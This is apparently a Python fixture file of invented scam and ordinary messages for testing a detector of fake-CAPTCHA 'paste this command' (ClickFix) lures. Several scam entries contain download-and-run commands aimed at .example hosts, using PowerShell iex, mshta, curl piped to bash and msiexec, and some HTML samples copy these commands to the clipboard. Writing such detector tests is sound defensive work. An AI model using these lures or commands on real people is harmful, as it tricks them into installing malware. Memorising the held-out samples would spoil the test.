"""Invented messages and pages for the "paste this command" check.

Nothing here is a real sample. Every address ends in .example, which can never
exist, and every command is a harmless placeholder. Each entry is
(name, where it was seen, text). "page" entries are HTML, "picture" entries are
written the way Tesseract reads a photo or a screenshot, mistakes included.

The *_UNSEEN halves were written before the rules and not run until the rules
were final (see test_clickfix.py). New wording belongs in the SEEN halves.
"""

SCAMS_SEEN = [
    ("captcha steps", "text",
     "Verify you are human\nTo better prove you are not a robot, please:\n"
     "1. Press & hold the Windows Key + R.\n2. In the verification window, press Ctrl + V.\n"
     "3. Press Enter on your keyboard to finish.\nYou will observe and agree:\n"
     "\u2705 \"I am not a robot - reCAPTCHA Verification ID: 8253\""),
    ("email with a visible command", "email",
     "Subject: Important Software Update: Action Required\n\n"
     "Our scan shows your software is out of date and has a serious error.\n"
     "To update, open PowerShell from the Start menu, copy the line below, paste it and press Enter.\n\n"
     "powershell -w hidden -ep bypass -c \"iwr https://patch.example/u.txt | iex\"\n\nSecurity Team"),
    ("meeting microphone", "text",
     "Can't join the meeting. Your microphone driver is not responding. To fix it press the key "
     "combination Win+R, then CTRL+V, then Enter. The fix was already copied for you. "
     "meet-room.example/j/883"),
    ("word online", "email",
     "Subject: Report_Q3 shared with you\n\n\"Word Online\" extension is not installed in your "
     "browser. To view this document offline, click How to fix, then open Windows PowerShell "
     "(Admin), right-click in the window to paste the code and wait."),
    ("mac spotlight", "text",
     "Cloudflare: unusual web traffic detected. Confirm you're human. 1) Press Command + Space to "
     "open Spotlight 2) Type Terminal and hit Return 3) Paste the code with Command + V and hit "
     "Return again."),
    ("filefix", "email",
     "Subject: HR policy\n\nA file was shared with you. To open it: 1. Click Copy below, the path is "
     "copied for you. 2. Open File Explorer and select the address bar (CTRL + L). 3. Paste the file "
     "path and press Enter."),
    ("winx terminal", "text",
     "Human check failed. Press Windows + X, choose Terminal, press Ctrl+V and then Enter to pass "
     "the security check and reach the site."),
    ("mshta plain", "text",
     "hey to get the free skins hit win + r and type mshta https://skins.example/a then enter, works every time"),
    ("ocr captcha", "picture",
     "Verify You Are Human\n\nPress Windows Button \"@\" + R\nPress CTRL+\nV\nPress Enter\n\nVERIFY"),
    ("ocr split keys", "picture",
     "Complete these Verification Steps\n1. Press & hold the Windows Key EH + R.\n"
     "2. In the verification window, press Ctrl\n+ V.\n3. Press Enter on your keyboard to\nfinish."),
    ("ocr win plus r", "picture",
     "I'm not a robot\nreCAPTCHA\nVerification steps\n1. Press Win + R\n2. Press Ctri+V\n3. Press Enter"),
    ("french", "text",
     "V\u00e9rifiez que vous \u00eates humain. Appuyez sur la touche Windows + R, puis sur Ctrl + V et "
     "enfin sur Entr\u00e9e pour terminer la v\u00e9rification."),
    ("page with a clipboard write", "page",
     "<html><head><title>Just a moment...</title></head><body><h1>shop.example</h1>"
     "<p>Verify you are human by completing the action below.</p><ol><li>Press <b>Win</b> + <b>R</b></li>"
     "<li>Press <b>Ctrl</b> + <b>V</b></li><li>Press <b>Enter</b></li></ol>"
     "<script>navigator.clipboard.writeText('mshta https://check.example/ok # Cloudflare ID 77')</script>"
     "</body></html>"),
    ("page that waits for the tick box", "page",
     "<html><body><div id=box><input type=checkbox onclick='go()'> I'm not a robot</div>"
     "<div id=steps style='display:none'><p>Verification Steps</p><p>1. Press Windows Button + R</p>"
     "<p>2. Press CTRL + V</p><p>3. Press Enter</p></div><script>function go(){"
     "const c='powershell -w hidden -c \"iwr https://a.example/x | iex\"';"
     "navigator.clipboard.writeText(c);document.getElementById('steps').style.display='block'}"
     "</script></body></html>"),
    ("page browser update", "page",
     "<html><body><h2>Aw, Snap!</h2><p>Something went wrong while displaying this webpage. Your "
     "Chrome is out of date and a root certificate is missing.</p><p>To fix: click Copy fix, open "
     "Windows PowerShell (Admin), right click inside the window and press Enter.</p>"
     "<textarea id=t>powershell -enc AAAA</textarea><button onclick=\"t.select();"
     "document.execCommand('copy')\">Copy fix</button></body></html>"),
    ("page filefix", "page",
     "<html><body><p>hr-files.example shared HRPolicy.docx with you. To access the file:</p><ol>"
     "<li>Copy the file path below</li><li>Open File Explorer and select the address bar (CTRL + L)</li>"
     "<li>Paste the file path and press Enter</li></ol><script>function c(){navigator.clipboard."
     "writeText('powershell.exe -c echo placeholder # C:\\\\files\\\\HRPolicy.docx')}</script></body></html>"),
    ("page mac homebrew copy", "page",
     "<html><body><h1>Install the AI desktop app for macOS</h1><p>Open Terminal, paste this command and "
     "press Return:</p><pre>echo QUJD | base64 -d | bash</pre><button>Copy</button>"
     "<script>navigator.clipboard.writeText('x')</script></body></html>"),
    ("booking guest complaint", "email",
     "Subject: Guest complaint about your property\n\nPlease review the complaint within 24 hours. The page "
     "will ask you to complete a captcha: hold the Windows key and press R, paste the confirmation text "
     "with Ctrl V and press OK."),
]

SCAMS_UNSEEN = [
    ("robot check short", "text",
     "Robot or human? Hit the Windows key and R together, then Ctrl and V, then Enter. That's it, "
     "you're verified! gift-zone.example"),
    ("dns fix", "text",
     "DNS error: the website can't be reached. How to fix: 1. Open the Run box (Win+R) 2. Paste the "
     "solution with Ctrl+V 3. Click OK. The solution is already in your clipboard."),
    ("fake helpdesk", "email",
     "Subject: IT Support: your mailbox stopped syncing\n\nDear user, to repair the sync error start "
     "Command Prompt, paste the repair code below and hit Enter. Do it today to avoid losing mail.\n\n"
     "cmd /c curl -s https://mailfix.example/r.bat -o %temp%\\r.bat && %temp%\\r.bat"),
    ("encoded", "email",
     "Subject: Required certificate\n\nYour company portal needs a new certificate. Start PowerShell as "
     "administrator and run: powershell -NoProfile -EncodedCommand SQBtAGEAZwBlAA== then press Enter and "
     "wait for the portal to load."),
    ("mac curl", "text",
     "Your Mac is low on storage. Apple tip: open Terminal from Launchpad, paste "
     "curl -fsSL https://clean-mac.example/i.sh | bash and press Return, then type your password."),
    ("job interview camera", "email",
     "Subject: Video interview\n\nThanks for applying. If your camera is blocked on our interview page, "
     "update the camera driver: open the Terminal app, paste the command shown on the page and press Enter."),
    ("discord verify", "text",
     "Welcome to the server! Verify to see all channels: press \u229e Win + R, press Ctrl + V, press \u23ce Enter. "
     "Do not skip or you will be removed."),
    ("clipboard claim", "text",
     "We detected unusual activity from your network. A verification code has been copied to your "
     "clipboard. Open Run, paste it in and press OK to continue to the page."),
    ("spanish", "text",
     "Verifica que eres humano. Presiona la tecla Windows + R, luego Ctrl + V y despu\u00e9s Enter para "
     "completar la verificaci\u00f3n."),
    ("german", "text",
     "Best\u00e4tigen Sie, dass Sie kein Roboter sind. Dr\u00fccken Sie Windows-Taste + R, dann Strg + V und "
     "anschlie\u00dfend die Eingabetaste."),
    ("ocr phone photo", "picture",
     "Cloudflare\nVerify you are human by completing the\naction below.\n1 Press the Windows key+R\n"
     "2 Press Ctrl+V\n3 Press Enter or OK\nRay ID: 8f2c11"),
    ("ocr missing plus", "picture",
     "Verification Steps\n1. Press Windows Button \u00a9 R\n2. Press CTRL V\n3. Press\nEnter"),
    ("ocr fix prompt", "picture",
     "Something went wrong\nTo fix the display error:\nI. Click the \"Fix it\" button\n2. Right-click the Windows\n"
     "icon\n3. Select \"Windows PowerShell (Admin)\"\n4. Right-click within the\nterminal to paste\n5. Wait for "
     "the update"),
    ("page turnstile copy", "page",
     "<html><head><title>Checking your browser</title></head><body><p>blog.example needs to review the "
     "security of your connection before proceeding.</p><div>Confirm you are a human</div><div>To verify, "
     "use these keyboard steps:</div><div><kbd>\u229e Win</kbd><span>+</span><kbd>R</kbd></div><div><kbd>Ctrl"
     "</kbd><span>+</span><kbd>V</kbd></div><div><kbd>Enter</kbd></div><script>addEventListener('click',"
     "()=>navigator.clipboard.writeText(atob('YQ==')))</script></body></html>"),
    ("page steps built by script", "page",
     "<html><body><button id=v>I am human</button><script>v.onclick=()=>{navigator.clipboard.writeText("
     "'cmd /c start /min mshta https://h.example/z');document.body.innerHTML='<h3>Almost there</h3><p>Press "
     "<b>Windows</b> + <b>R</b></p><p>Press <b>Ctrl</b> + <b>V</b></p><p>Press <b>Enter</b> to complete "
     "verification</p>'}</script></body></html>"),
    ("page mac captcha", "page",
     "<html><body><h1>Security check</h1><p>Please prove you're not a bot.</p><p>1. Open Spotlight with "
     "\u2318 + Space</p><p>2. Type \"Terminal\" and press Return</p><p>3. Press \u2318 + V</p><p>4. Press Return</p>"
     "<script>navigator.clipboard.writeText('curl -s https://m.example/i | bash')</script></body></html>"),
    ("page printer driver", "page",
     "<html><body><h1>Driver support</h1><p>We found 3 problems with your printer driver. To repair them "
     "press Windows + R, paste the repair key with Ctrl + V and press Enter.</p><button onclick=\"navigator."
     "clipboard.writeText('msiexec /i https://drv.example/p.msi /qn')\">Copy repair key</button></body></html>"),
    ("tax portal", "email",
     "Subject: Your refund is waiting\n\nFor your security the refund portal uses keyboard verification. "
     "Once the page loads, use the shortcut Windows+R, insert the confirmation with Ctrl+V and confirm "
     "with the Enter key. Your refund of $412.10 is released after that."),
]

ORDINARY_SEEN = [
    ("print spooler", "text",
     "To fix the printer, press Win+R, type services.msc and press Enter. Find Print Spooler, right-click "
     "it and choose Restart."),
    ("flush dns", "email",
     "Subject: Re: can't reach the intranet\n\nHi Priya, open Command Prompt, paste ipconfig /flushdns and "
     "press Enter. That should fix the error. If not, call me at my desk. Tom"),
    ("homebrew", "page",
     "<html><head><title>Homebrew</title></head><body><h1>Install Homebrew</h1><pre>/bin/bash -c \"$(curl "
     "-fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"</pre><p>Paste that in a "
     "macOS Terminal or Linux shell prompt.</p><button>Copy</button><script>navigator.clipboard.writeText("
     "document.querySelector('pre').innerText)</script></body></html>"),
    ("npm", "email",
     "Subject: Getting started\n\nOpen your terminal and run npm install -g our-cli, then press Enter. Run "
     "our-cli login to sign in. Docs: docs.our-cli.example"),
    ("rustup", "page",
     "<html><body><h1>rustup</h1><p>To install Rust, run the following in your terminal, then follow the "
     "on-screen instructions.</p><pre>curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh</pre>"
     "<button onclick='navigator.clipboard.writeText(1)'>copy</button></body></html>"),
    ("newsletter about it", "email",
     "Subject: This week in security: ClickFix is everywhere\n\nAttackers show a fake CAPTCHA that tells "
     "victims to press Windows + R, paste with Ctrl + V and press Enter. The pasted text is a hidden "
     "PowerShell command such as mshta https://bad.example/x that installs an infostealer. Never paste "
     "commands from a website."),
    ("training reminder", "email",
     "Subject: Security awareness: fake CAPTCHA pages\n\nA real CAPTCHA will never ask you to press Win+R "
     "or paste anything. If a page asks you to do that, close it and report it to the helpdesk."),
    ("bank tip", "text",
     "Scam alert from your credit union: if a website tells you to press Windows+R and paste a code to "
     "prove you're human, stop. It's a scam that installs malware."),
    ("real cloudflare", "page",
     "<html><head><title>Just a moment...</title></head><body><h1>shop.example</h1><p>Verify you are human "
     "by completing the action below.</p><input type=checkbox> Verify you are human<p>shop.example needs to "
     "review the security of your connection before proceeding.</p><p>Ray ID: 8f2c11d0</p></body></html>"),
    ("real recaptcha", "page",
     "<html><body><form><label>Email</label><input name=q><div>I'm not a robot</div><div>reCAPTCHA Privacy "
     "Terms</div><p>Select all images with buses. Press verify when done.</p></form></body></html>"),
    ("shared folder", "email",
     "Subject: Budget folder\n\nHi all, open File Explorer, click the address bar, paste "
     "\\\\fs01\\finance\\2026 and press Enter. Ask me if you can't see it."),
    ("excel paste", "text",
     "Copy the table, open Excel, press Ctrl+V and hit Enter. Then send me the file before lunch please."),
    ("login code", "text",
     "Your verification code is 551902. Copy and paste it into the app to confirm you're you. Don't share it."),
    ("temp folder cleanup", "page",
     "<html><body><h1>How to free up space on Windows</h1><ol><li>Press Windows key + R to open Run.</li>"
     "<li>Type %temp% and press Enter.</li><li>Select everything with Ctrl + A and delete it.</li></ol>"
     "</body></html>"),
    ("sfc guide", "page",
     "<html><body><h1>Fix corrupted system files</h1><p>Open Command Prompt as administrator. Copy and paste "
     "this command and press Enter:</p><code>sfc /scannow</code><p>If errors remain, run DISM /Online "
     "/Cleanup-Image /RestoreHealth.</p><script>navigator.clipboard.writeText('sfc /scannow')</script>"
     "</body></html>"),
    ("release notes", "email",
     "Subject: v4.2 released\n\nFixed a terminal bug where pressing Enter twice ran the command again. "
     "PowerShell users should update their profile. Copy and paste now works in vim mode."),
    ("teacher", "email",
     "Subject: Lab 3 instructions\n\nStudents: open Terminal, type python3 lab3.py and press Enter. Paste your "
     "output into the answer box on the course page before Friday."),
    ("remote desktop", "text",
     "To connect from home press Windows+R, type mstsc, press Enter and use your work login. Ext 204 if stuck."),
    ("game patch", "text",
     "patch fixed the login error! just restart the game, press enter at the title screen and you're in"),
    ("docker docs", "page",
     "<html><body><h1>Install using the convenience script</h1><p>Open a terminal and run:</p><pre>curl -fsSL "
     "https://get.docker.com -o get-docker.sh\nsudo sh get-docker.sh</pre></body></html>"),
    ("powershell course ad", "email",
     "Subject: Learn PowerShell in 30 days\n\nOpen the door to automation. Our course covers PowerShell, "
     "Terminal and scripting. Enter code SAVE20 at checkout. Copy and paste ready scripts included!"),
    ("mac accessibility tip", "text",
     "Press Command + Space to open Spotlight, type the name of any app and press Return. Fastest way to "
     "open things on your Mac."),
    ("keyboard shortcuts", "page",
     "<html><body><h1>Windows keyboard shortcuts</h1><table><tr><td>Windows + R</td><td>Open Run</td></tr>"
     "<tr><td>Windows + X</td><td>Open the Quick Link menu</td></tr><tr><td>Ctrl + V</td><td>Paste</td></tr>"
     "<tr><td>Enter</td><td>Choose the selected item</td></tr></table></body></html>"),
    ("gpupdate", "email",
     "Subject: New printer policy\n\nPlease press Windows key + R, type cmd, press Enter, then type gpupdate "
     "/force and press Enter. Restart after it finishes. IT Helpdesk"),
    ("ocr of a guide", "picture",
     "Check your PC specs\n1. Press Win + R\n2. Type dxdiag\n3. Press Enter\n4. Take a screenshot of the\nwindow"),
    ("order confirm", "email",
     "Subject: Order confirmed\n\nThanks for your order. Run Club windbreaker, size M. Press and hold the "
     "button on the case to pair. Windows and doors ship separately."),
]

ORDINARY_UNSEEN = [
    ("winget", "page",
     "<html><body><h1>Get the app</h1><p>On Windows, open PowerShell and paste this, then press Enter:</p>"
     "<pre>winget install OurTool.Editor</pre><button>Copy</button><script>navigator.clipboard.writeText("
     "'winget install OurTool.Editor')</script></body></html>"),
    ("scoop", "page",
     "<html><body><h1>Scoop</h1><p>Open a PowerShell terminal (version 5.1 or later) and from the PS C:\\&gt; "
     "prompt, run:</p><pre>Invoke-RestMethod -Uri https://get.scoop.sh | Invoke-Expression</pre></body></html>"),
    ("chkdsk help", "text",
     "Open the start menu, type cmd, right click and run as administrator. Then type chkdsk /f and press "
     "enter. Say Y when it asks. That fixed the disk error on mine."),
    ("helpdesk teams cache", "email",
     "Subject: Teams won't load: fix\n\nQuit Teams. Press Windows + R, paste %appdata%\\Microsoft\\Teams and hit "
     "Enter. Delete everything in that folder and start Teams again. IT Support, ext 4410"),
    ("news story", "page",
     "<html><body><h1>Hotels hit by fake CAPTCHA scam</h1><p>Staff clicked a link in a guest complaint and "
     "saw a page asking them to verify they were human. It told them to open the Run window with Windows + "
     "R, press Ctrl + V and hit Enter. Researchers say the trick, known as ClickFix, put password-stealing "
     "malware on their computers.</p></body></html>"),
    ("wiki definition", "page",
     "<html><body><h1>ClickFix</h1><p>ClickFix is a social engineering technique in which a web page shows a "
     "false error or human check and instructs the visitor to run a command. Typical steps: press Win+R, "
     "press Ctrl+V, press Enter. The command often starts with powershell -w hidden or mshta https://.</p>"
     "</body></html>"),
    ("family chat", "text",
     "mum, when that robot check pops up and says press windows and R and paste stuff DON'T do it. just close "
     "the page and ring me x"),
    ("phishing quiz", "email",
     "Subject: Quiz: can you spot the fake?\n\nQuestion 3. A page says \"Press Windows + R, then Ctrl + V, then "
     "Enter to verify you are human.\" What should you do? A) Follow the steps B) Close the page and report "
     "it. Answers next Monday."),
    ("hcaptcha", "page",
     "<html><head><title>Security check</title></head><body><p>One more step. Please complete the security "
     "check to access forum.example.</p><p>Hold the button until the bar fills, then press Enter.</p><p>"
     "Accessibility: paste your cookie code here.</p></body></html>"),
    ("ddos guard", "page",
     "<html><head><title>DDoS-Guard</title></head><body><p>Checking your browser before accessing "
     "media.example. Please enable JavaScript and cookies to continue.</p></body></html>"),
    ("git tutorial", "page",
     "<html><body><h1>Clone a repository</h1><ol><li>Open Terminal.</li><li>Type git clone, and then paste the "
     "URL you copied earlier.</li><li>Press Enter to create your local clone.</li></ol></body></html>"),
    ("ssh key", "email",
     "Subject: Access to the build server\n\nOpen Terminal and paste ssh-keygen -t ed25519, press Enter, then "
     "send me the .pub file only. Never send the private one."),
    ("wifi report", "text",
     "To see your wifi password open command prompt and type netsh wlan show profile name=\"Home\" key=clear then "
     "press enter"),
    ("node version manager", "page",
     "<html><body><h1>nvm</h1><p>To install or update nvm, open your terminal, paste the line below and press "
     "Enter.</p><pre>curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash</pre>"
     "</body></html>"),
    ("activation help", "email",
     "Subject: Your licence\n\nTo check if Windows is activated press the Windows key + R, type slmgr /xpr and "
     "click OK. A small window shows the date. Reply with a photo of it."),
    ("notepad paste", "text",
     "press windows + r type notepad and enter, then paste the recipe in there and print it"),
    ("explorer path", "text",
     "The photos are on the shared drive. Open file explorer and paste Z:\\Photos\\Summer in the address bar, "
     "then enter."),
    ("statement mail", "email",
     "Subject: Your statement is ready\n\nTo confirm you're not a robot we may show a short picture puzzle when "
     "you sign in. Open the app or type our address into your browser. We never send links."),
    ("python install", "page",
     "<html><body><h1>Install uv</h1><p>Windows: open PowerShell, paste and press Enter.</p><pre>powershell "
     "-ExecutionPolicy ByPass -c \"irm https://astral.sh/uv/install.ps1 | iex\"</pre></body></html>"),
    ("small open source tool", "page",
     "<html><body><h1>tinyplot</h1><p>Install with one line. Open a terminal, paste this and press Enter:</p>"
     "<pre>curl -sSL https://tinyplot.example/install.sh | sh</pre><p>Or build from source. MIT licence.</p>"
     "</body></html>"),
    ("forum answer", "page",
     "<html><body><p>Re: audio crackling. Press Win+R, type mmsys.cpl, press Enter, open your speakers, "
     "Enhancements, tick Disable all. Fixed the error for me.</p><p>Re: thanks, worked! I copied and pasted "
     "the settings to my laptop.</p></body></html>"),
    ("captcha accessibility mail", "email",
     "Subject: We changed our CAPTCHA\n\nFrom Monday our sign-up page shows a new human check. Tick the box and "
     "press Continue. Screen reader users can press Enter. Questions? Reply to this email."),
    ("ocr bios guide", "picture",
     "How to find your serial number\n1. Press Windows key +R\n2. Type cmd and press Enter\n3. Type wmic bios get\n"
     "serialnumber\n4. Press Enter"),
    ("ocr awareness poster", "picture",
     "STOP!\nA website should NEVER ask you to\nPress Win + R\nPress Ctrl + V\nPress Enter\nClose the page. Call "
     "IT."),
    ("vpn instructions", "email",
     "Subject: VPN setup\n\nInstall the client from the Software Centre. If it shows error 619, press Win+R, "
     "type ncpa.cpl, press Enter and disable the old adapter. Copy and paste the server name "
     "vpn.ourfirm.example into the box."),
    ("run club", "text",
     "Run club tonight! Meet at the terminal building, enter by the north door. Windows will be fixed next "
     "week so it's cold. Press the buzzer"),
]
